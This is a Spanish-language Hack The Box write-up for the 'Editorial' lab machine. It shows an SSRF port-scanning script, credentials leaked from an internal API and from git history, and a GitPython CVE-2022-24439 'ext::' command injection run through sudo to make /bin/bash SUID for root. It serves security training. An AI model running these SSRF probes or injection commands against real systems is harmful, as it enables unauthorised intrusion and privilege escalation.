___
Tags: #Editorial #htb #Linux #SSRF
___

# Editorial

## Información General

**- Dificultad:** Fácil <br>
**- Sistema operativo:** Linux <br>
**- Fecha de resolución:** 13/10/2026 <br>
**- Enlace:** [Editorial](https://app.hackthebox.com/machines/Editorial?tab=play_machine)

## Listado de Vulnerabilidades Identificadas

El **SSRF** (Server-Side Request Forgery) es una vulnerabilidad en la que un atacante manipula una aplicación para obligar al servidor a enviar peticiones HTTP hacia destinos no autorizados. A diferencia del Open Redirect, donde el navegador del usuario es el que se desvía, aquí es el propio servidor el que realiza la petición, lo que le permite acceder de forma indebida a redes internas, paneles de administración ocultos o servicios protegidos que normalmente estarían fuera del alcance del atacante.

---

- **SSRF (Server-Side Request Forgery):** Encontrado en el formulario de subida de portadas de libros (`/upload-cover`), permitiendo obligar al servidor interno a realizar peticiones HTTP hacia la propia máquina para escanear puertos y acceder a servicios locales.
    
- **Exposición de API interna:** Se descubrió un servicio web oculto escuchando en el puerto 5000 que exponía endpoints con información interna de la aplicación.
    
- **Credenciales expuestas en el historial de Git:** Se encontraron contraseñas y datos de acceso sensibles de los usuarios (`dev` y `prod`) que habían sido descartados o modificados en los registros de commits del repositorio local.
    
- **Ejecución de comandos remotos (RCE) por librería vulnerable (CVE-2022-24439):** Una vulnerabilidad en la librería `GitPython` (`from git import Repo`), la cual procesaba de forma insegura la entrada del usuario en un script ejecutado con permisos de `sudo`, permitiendo inyectar comandos del sistema operativo.

## Reconocimiento

**HTB** nos proporciona la ip de la máquina objetivo **10.129.81.79**

### Ping

Dependiendo del resultado podemos deducir si es una máquina linux o window, por ejemplo:

```
ping -c 1 10.129.81.79
```

Su ttl es 63. Por tanto, es Linux.

## Enumeración

### Escaneo de puertos abiertos

#### Escaneo de puerto TCP

El comando que uso con nmap es:

```
sudo nmap -p- --open -sS -sC -sV --min-rate 2000 -n -Pn 10.129.81.79
```

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.7 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 0d:ed:b2:9c:e2:53:fb:d4:c8:c1:19:6e:75:80:d8:64 (ECDSA)
|_  256 0f:b9:a7:51:0e:00:d5:7b:5b:7c:5f:bf:2b:ed:53:a0 (ED25519)
80/tcp open  http    nginx 1.18.0 (Ubuntu)
|_http-title: Did not follow redirect to http://editorial.htb
|_http-server-header: nginx/1.18.0 (Ubuntu)
```

| Open port | Service | Version                                                      |
| --------- | ------- | ------------------------------------------------------------ |
| 22        | ssh     | OpenSSH 8.9p1 Ubuntu 3ubuntu0.7 (Ubuntu Linux; protocol 2.0) |
| 80        | http    | nginx 1.18.0 (Ubuntu)                                        |

Basándonos en las versiones de OpenSSH, es probable que el servidor esté utilizando Ubuntu 22.04 Jammy.

El servidor web está redirigiendo a `editorial.htb`. Agregaré este dominio a mi archivo `/etc/hosts`.

### Website - TCP 80

Esta página está destinada a una editorial de libros.

<p align="center">
<img src="images/Machines editorial.png" width="600" alt="Resultado de Nmap">
</p>

Hay un formulario de suscripción a un boletín al final de la página, pero al enviarlo, solo se envía una solicitud GET a la página sin incluir el correo electrónico. Tampoco se envía ningún dato al utilizar la barra de búsqueda en la parte superior.

El enlace "Acerca de" ( `/about` ) tiene otra página con información limitada, aunque incluye una dirección de correo electrónico, `submissions@editorial.htb` :

<p align="center">
<img src="images/Editorial about.png" width="600" alt="Resultado de Nmap">
</p>

El enlace "Publicar con nosotros" ( `/upload` ) incluye un formulario para subir libros:

<p align="center">
<img src="images/Editorial upload.png" width="600" alt="Resultado de Nmap">
</p>

Intentaré completar el formulario con una URL que apunte a mi servidor, pero al hacer clic en "Enviar información del libro", no hay opción de contacto. Sin embargo, si uso el botón "Preview", sí funciona. `http://10.10.14.157/test`

<p align="center">
<img src="images/Editorial test.png" width="600" alt="Resultado de Nmap">
</p>

Lo que se observa en las imágenes es una vulnerabilidad de **SSRF (Server-Side Request Forgery)**, en la cual al introducir una URL controlada por ti en el campo del formulario web, se fuerza al servidor objetivo a realizar una petición HTTP hacia tu máquina atacante, tal como lo evidencia la conexión recibida en mi terminal con Netcat y el uso de `python-requests`; este fallo es altamente crítico ya que permite a un atacante escanear redes internas, interactuar con servicios locales no expuestos al exterior o extraer información sensible de la infraestructura.

<p align="center">
<img src="images/Editorial nclvnp.png" width="600" alt="Resultado de Nmap">
</p>

Si sirvo un archivo de imagen ( `htb.jpg` ) a través de mi servidor web de Python ( `python -m http.server 80` ) y proporciono esa URL, entonces lo descarga. El comando para crear la imagen `convert -size 800x600 xc:blue imagen.jpg`

<p align="center">
<img src="images/Editorial blue.png" width="600" alt="Resultado de Nmap">
<img src="images/Editorial http80.png" width="600" alt="Resultado de Nmap">
</p>

La respuesta HTTP incluye la ruta a la imagen que ahora se ha subido en Editorial:

<p align="center">
<img src="images/Editorial jpeg.png" width="600" alt="Resultado de Nmap">
</p>

Si visitamos la pagina que se ha subido `http://editorial.htb/static/images/unsplash_photo_1630734277837_ebe62757b6e0.jpeg` aparece lo siguiente: 

<p align="center">
<img src="images/Editorial imagen blanco.png" width="600" alt="Resultado de Nmap">
</p>

#### SSRF

Se crea el archivo `test.txt` simplemente como un **truco para cumplir con los requisitos técnicos del formulario** de subida de archivos que procesa la aplicación web. El código backend del servidor está programado para esperar obligatoriamente dos parámetros en la petición POST (`bookurl` para la ruta y `bookfile` para adjuntar un documento real), por lo que si omites el archivo adjunto, el servidor rechaza la petición de inmediato con un error antes siquiera de procesar el puerto que te interesa evaluar.

```
echo 'test' > test.txt
```

El script automatiza un ataque de **SSRF (Server-Side Request Forgery)** utilizando un diccionario de puertos (`common-http-ports.txt`). Mediante un bucle `for`, recorre cada puerto enviando una petición HTTP por POST a la web de _Editorial_ con dos campos obligatorios: un archivo de texto de relleno (`testfile`) y el parámetro `bookurl`, ordenándole al servidor que intente descargar una imagen desde su propia interfaz local (`127.0.0.1` en el puerto evaluado).

```
#!/bin/bash

ports=$(cat /usr/share/seclists/Discovery/Infrastructure/common-http-ports.txt)

for port in $ports; do
  res=$(curl -s -X POST http://editorial.htb/upload-cover -F "bookurl=http://127.0.0.1:$port" -F "bookfile=@test.txt")
  echo -ne "$port - $res                    \r"
  if ! [ "$res" == "/static/images/unsplash_photo_1630734277837_ebe62757b6e0.jpeg" ]; then
    echo -e "\nPort: $port"
    echo "$res"
  fi
done
echo
```

La aplicación web funciona como un intermediario o "puente" y tiene un comportamiento predecible: si el puerto al que intenta conectarse está cerrado o da error, descarga y muestra una imagen genérica por defecto (`unsplash_photo...`). Sin embargo, cuando el script probó el **puerto 5000**, el servidor interno logró establecer conexión con éxito con un servicio oculto que estaba escuchando ahí, lo que alteró la respuesta habitual de la aplicación y devolvió una ruta única de subida (`static/uploads/...`), delatando de forma indirecta que ese puerto interno está abierto y activo.

<p align="center">
<img src="images/Editorial tryports.sh.png" width="600" alt="Resultado de Nmap">
</p>

Pararemos el ataque y lanzaremos esa **_petición_** por la web.

<p align="center">
<img src="images/Editorial imagenjpg.png" width="600" alt="Resultado de Nmap">
</p>

Al pulsar el **_"Preview"_** tendremos que hacer clic derecho en el icono de la imagen "rota" y abrirla en una nueva pestaña.

<p align="center">
<img src="images/Editorial fotorota.png" width="600" alt="Resultado de Nmap">
</p>

Al usar el comando `file` veremos que se trata de un JSON 

<p align="center">
<img src="images/Editorial json.png" width="600" alt="Resultado de Nmap">
</p>

Por lo que podemos usar `jq` para visualizar el archivo en un mejor formato.

```
cat 6102d28d-c7f4-47c3-81b3-dac588ba417b | jq
```

```json
{
  "messages": [
    {
      "promotions": {
        "description": "Retrieve a list of all the promotions in our library.",
        "endpoint": "/api/latest/metadata/messages/promos",
        "methods": "GET"
      }
    },
    {
      "coupons": {
        "description": "Retrieve the list of coupons to use in our library.",
        "endpoint": "/api/latest/metadata/messages/coupons",
        "methods": "GET"
      }
    },
    {
      "new_authors": {
        "description": "Retrieve the welcome message sended to our new authors.",
        "endpoint": "/api/latest/metadata/messages/authors",
        "methods": "GET"
      }
    },
    {
      "platform_use": {
        "description": "Retrieve examples of how to use the platform.",
        "endpoint": "/api/latest/metadata/messages/how_to_use_platform",
        "methods": "GET"
      }
    }
  ],
  "version": [
    {
      "changelog": {
        "description": "Retrieve a list of all the versions and updates of the api.",
        "endpoint": "/api/latest/metadata/changelog",
        "methods": "GET"
      }
    },
    {
      "latest": {
        "description": "Retrieve the last version of api.",
        "endpoint": "/api/latest/metadata",
        "methods": "GET"
      }
    }
  ]
}
```

Parece ser que hemos obtenido la información de una **API** y a todos sus **_endpoints_** entre los encontramos el siguiente:

<p align="center">
<img src="images/Editorial authoprs.png" width="600" alt="Resultado de Nmap">
</p>

En este **_endpoint_** encontramos el mensaje que se envía a los nuevos autores.

Para intentar ver su contenido vamos a realizar el mismo proceso que con el ejemplo anterior.

<p align="center">
<img src="images/Editorial ssrrf authores.png" width="600" alt="Resultado de Nmap">
</p>

Descargaremos el archivo y lo visualizaremos con `jq`.

```
cat 300e76e8-2dc6-4336-b46f-83338825bb66 | jq 
```

<p align="center">
<img src="images/Editorial credenciales.png" width="600" alt="Resultado de Nmap">
</p>

Se puede apreciar las siguientes credenciales **dev**:**dev080217_devAPI!@**

Con estas nuevas credenciales obtenida se intenta acceder por ssh

```
ssh dev@editorial.htb
id
```

<p align="center">
<img src="images/Editorial id.png" width="600" alt="Resultado de Nmap">
</p>

Obtenemos la flag del user.txt `e5edb1c194cd87d40cce4765b6de1420`

## Explotación

Se encuentra una carpeta llamada **apps** dentro nos encontramos un proyecto de git.

```
ls -la
```

<p align="center">
<img src="images/Editorial ls -la.png" width="600" alt="Resultado de Nmap">
</p>

Se usa este comando `git status` para ver el estado actual del proyecto

```
deleted:    app_api/app.py
	deleted:    app_editorial/app.py
	deleted:    app_editorial/static/css/bootstrap-grid.css
	deleted:    app_editorial/static/css/bootstrap-grid.css.map
	deleted:    app_editorial/static/css/bootstrap-grid.min.css
	deleted:    app_editorial/static/css/bootstrap-grid.min.css.map
	deleted:    app_editorial/static/css/bootstrap-grid.rtl.css
	deleted:    app_editorial/static/css/bootstrap-grid.rtl.css.map
	deleted:    app_editorial/static/css/bootstrap-grid.rtl.min.css
	deleted:    app_editorial/static/css/bootstrap-grid.rtl.min.css.map
	deleted:    app_editorial/static/css/bootstrap-reboot.css
	deleted:    app_editorial/static/css/bootstrap-reboot.css.map
	deleted:    app_editorial/static/css/bootstrap-reboot.min.css
	deleted:    app_editorial/static/css/bootstrap-reboot.min.css.map
	deleted:    app_editorial/static/css/bootstrap-reboot.rtl.css
	deleted:    app_editorial/static/css/bootstrap-reboot.rtl.css.map
	deleted:    app_editorial/static/css/bootstrap-reboot.rtl.min.css
	deleted:    app_editorial/static/css/bootstrap-reboot.rtl.min.css.map
	deleted:    app_editorial/static/css/bootstrap-utilities.css
	deleted:    app_editorial/static/css/bootstrap-utilities.css.map
	deleted:    app_editorial/static/css/bootstrap-utilities.min.css
	deleted:    app_editorial/static/css/bootstrap-utilities.min.css.map
	deleted:    app_editorial/static/css/bootstrap-utilities.rtl.css
	deleted:    app_editorial/static/css/bootstrap-utilities.rtl.css.map
	deleted:    app_editorial/static/css/bootstrap-utilities.rtl.min.css
	deleted:    app_editorial/static/css/bootstrap-utilities.rtl.min.css.map
	deleted:    app_editorial/static/css/bootstrap.css
	deleted:    app_editorial/static/css/bootstrap.css.map
	deleted:    app_editorial/static/css/bootstrap.min.css
	deleted:    app_editorial/static/css/bootstrap.min.css.map
	deleted:    app_editorial/static/css/bootstrap.rtl.css
	deleted:    app_editorial/static/css/bootstrap.rtl.css.map
	deleted:    app_editorial/static/css/bootstrap.rtl.min.css
	deleted:    app_editorial/static/css/bootstrap.rtl.min.css.map
	deleted:    app_editorial/static/images/login-background.jpg
	deleted:    app_editorial/static/images/pexels-janko-ferlic-590493.jpg
	deleted:    app_editorial/static/images/pexels-min-an-694740.jpg
	deleted:    app_editorial/static/js/bootstrap.bundle.js
	deleted:    app_editorial/static/js/bootstrap.bundle.js.map
	deleted:    app_editorial/static/js/bootstrap.bundle.min.js
	deleted:    app_editorial/static/js/bootstrap.bundle.min.js.map
	deleted:    app_editorial/static/js/bootstrap.esm.js
	deleted:    app_editorial/static/js/bootstrap.esm.js.map
	deleted:    app_editorial/static/js/bootstrap.esm.min.js
	deleted:    app_editorial/static/js/bootstrap.esm.min.js.map
	deleted:    app_editorial/static/js/bootstrap.js
	deleted:    app_editorial/static/js/bootstrap.js.map
	deleted:    app_editorial/static/js/bootstrap.min.js
	deleted:    app_editorial/static/js/bootstrap.min.js.map
	deleted:    app_editorial/templates/about.html
	deleted:    app_editorial/templates/index.html
	deleted:    app_editorial/templates/upload.html
```

Parece que se han eliminado muchos archivos.

Con el comando `git log` podemos ver las diferentes versiones del proyecto.

```
commit 8ad0f3187e2bda88bba85074635ea942974587e8 (HEAD -> master)
Author: dev-carlos.valderrama <dev-carlos.valderrama@tiempoarriba.htb>
Date:   Sun Apr 30 21:04:21 2023 -0500

    fix: bugfix in api port endpoint

commit dfef9f20e57d730b7d71967582035925d57ad883
Author: dev-carlos.valderrama <dev-carlos.valderrama@tiempoarriba.htb>
Date:   Sun Apr 30 21:01:11 2023 -0500

    change: remove debug and update api port

commit b73481bb823d2dfb49c44f4c1e6a7e11912ed8ae
Author: dev-carlos.valderrama <dev-carlos.valderrama@tiempoarriba.htb>
Date:   Sun Apr 30 20:55:08 2023 -0500

    change(api): downgrading prod to dev
    
    * To use development environment.

commit 1e84a036b2f33c59e2390730699a488c65643d28
Author: dev-carlos.valderrama <dev-carlos.valderrama@tiempoarriba.htb>
Date:   Sun Apr 30 20:51:10 2023 -0500

    feat: create api to editorial info
    
    * It (will) contains internal info about the editorial, this enable
       faster access to information.

commit 3251ec9e8ffdd9b938e83e3b9fbf5fd1efa9bbb8
Author: dev-carlos.valderrama <dev-carlos.valderrama@tiempoarriba.htb>
Date:   Sun Apr 30 20:48:43 2023 -0500

    feat: create editorial app
    
    * This contains the base of this project.
    * Also we add a feature to enable to external authors send us their
       books and validate a future post in our editorial.
```

Entre las versiones mostradas encontramos una muy interesante y es la que tiene el comentario **_"downgrade prod to dev"_**.

<p align="center">
<img src="images/Editorial ae.png" width="600" alt="Resultado de Nmap">
</p>

Si seleccionamos el identificador del commit podemos usar `git show <identificador>` para ver los cambios.

```
git show b73481bb823d2dfb49c44f4c1e6a7e11912ed8ae
```

Aqui vemos que el mensaje que recibia el usuario **_prod_** fue cambiado para el usuario **_dev_** (que es el que hemos visto antes). En el mensaje eliminado también se pueden ver las **_credenciales_** para el usuario **prod**:**080217_Producti0n_2023!@**

<p align="center">
<img src="images/Editorial cosicas.png" width="600" alt="Resultado de Nmap">
</p>

Podemos ver si existe el usuario **_prod_** en el sistema viendo el **/etc/passwd**

<p align="center">
<img src="images/Editorial prod.png" width="600" alt="Resultado de Nmap">
</p>

Vemos que si que existe, por lo que usaremos el comando `su prod` para iniciar sesión habiendo completado así el **pivoting de usuario.**

<p align="center">
<img src="images/Editorial prod-1.png" width="600" alt="Resultado de Nmap">
</p>

## Escalada Privilegio

Una vez con la sesión del usuario **_prod_** podemos usar `sudo -l` para ver que comandos puede ejecutar **_prod_** como **_root_**.

Encontramos que prod puede ejecutar un **_script_** que se encuentra en /**_opt/internal_apps/clone_changes/_** (El simbolo * significa que hay que pasarle un argumento al script.) y **_/usr/bin/python3_**.

<p align="center">
<img src="images/Editorial cloneprod.png" width="600" alt="Resultado de Nmap">
</p>

Se trata de un **_script en python_** que parece clonar la **_URL_** que le pasemos como argumento.

```
cat /opt/internal_apps/clone_changes/clone_prod_change.py
```

Buscando información en internet encontramos que una de las librerías usadas en el script es **_vulnerable_**, concretamente `from git import Repo` la cual usa `GitPython`. Dicha libreria es vulnerable al [**_CVE-2022-24439_**](https://nvd.nist.gov/vuln/detail/cve-2022-24439?ref=d1h4ck.com). Dicha vulnerabilidad nos permite obtener **_RCE_** debido a un uso del **_input del usuario incorrecta_**, siendo posible **_inyectar_** una **_URL remota maliciosa_**.

<p align="center">
<img src="images/Editorial prod-2.png" width="600" alt="Resultado de Nmap">
</p>

Para comprobar si la versión de **_GitPython_** que se utiliza es vulnerable podemos usar esta **_PoC_** de prueba. [Ejemplo](https://github.com/gitpython-developers/GitPython/issues/1515?ref=d1h4ck.com).  
También podemos obtener más información sobre la vulnerabilidad en el siguiente [enlace](https://security.snyk.io/vuln/SNYK-PYTHON-GITPYTHON-3113858?ref=d1h4ck.com).

Nos situamos en **/tmp** y se ejecuta el siguiente comando:

```
sudo /usr/bin/python3 /opt/internal_apps/clone_changes/clone_prod_change.py 'ext::sh -c touch% /tmp/pwned'
```

El error de Git ocurre porque el protocolo `ext::` ejecuta el comando que le pasas pero espera recibir una respuesta estructurada propia de un repositorio, la cual un comando simple como `touch` no le da; sin embargo, a nivel de sistema operativo, **la orden sí llega a ejecutarse** justo antes de que Git falle y devuelva el código 128. Por lo tanto, el archivo `/tmp/pwned` **sí debería haberse creado** en la máquina, demostrando que la ejecución de comandos (RCE) a través de `sudo` funciona perfectamente a pesar de la queja del programa.

<p align="center">
<img src="images/Editorial pwened.png" width="600" alt="Resultado de Nmap">
</p>

A partir de este punto hay varias formas de obtener la escalada de privilegios:

**Script en bash**

Una de las opciones es crear un **_script en bash_** que simplemente otorgue permisos **_SUID_** a **_/bin/bash_** para poder spawnear un bash con privilegios de **_root_**.

```bash
#!/bin/bash

chmod u+s /usr/bin/bash
```

Ejecutaremos el comando cambiando `touch` por `bash` para indicarle que queremos ejecutar el contenido del argumento.

```
sudo /usr/bin/python3 /opt/internal_apps/clone_changes/clone_prod_change.py 'ext::sh -c bash% /tmp/shell.sh'

ls -l /bin/bash
```

<p align="center">
<img src="images/Editorial binbash.png" width="600" alt="Resultado de Nmap">
</p>

Con el comando `bash -p` ya podemos iniciar sesión como **_root_**.

```
bash -p

id
```

<p align="center">
<img src="images/Editorial bin bash.png" width="600" alt="Resultado de Nmap">
</p>

Con esto ya obtendríamos la **_flag_**.

Se obtiene la flag de root.txt `7d7344b3607c0bf33fdd60b98acdaa00`

## Conclusión

La resolución de la máquina **Editorial** de Hack The Box consistió en explotar inicialmente una vulnerabilidad de **SSRF (Server-Side Request Forgery)** en la funcionalidad de vista previa de portadas de libros, permitiendo descubrir un servicio interno oculto en el puerto 5000. A través de este hallazgo se enumeraron los endpoints de una API interna que revelaron credenciales de acceso. Tras acceder mediante SSH al usuario `dev`, se revisó el historial de commits en un repositorio Git local para recuperar credenciales del usuario `prod`. Finalmente, la escalada de privilegios a `root` se logró aprovechando una ejecución de comandos remota (RCE) mediante la vulnerabilidad CVE-2022-24439 en la librería GitPython, ejecutando un script con privilegios de superusuario para otorgar permisos SUID a la shell del sistema.
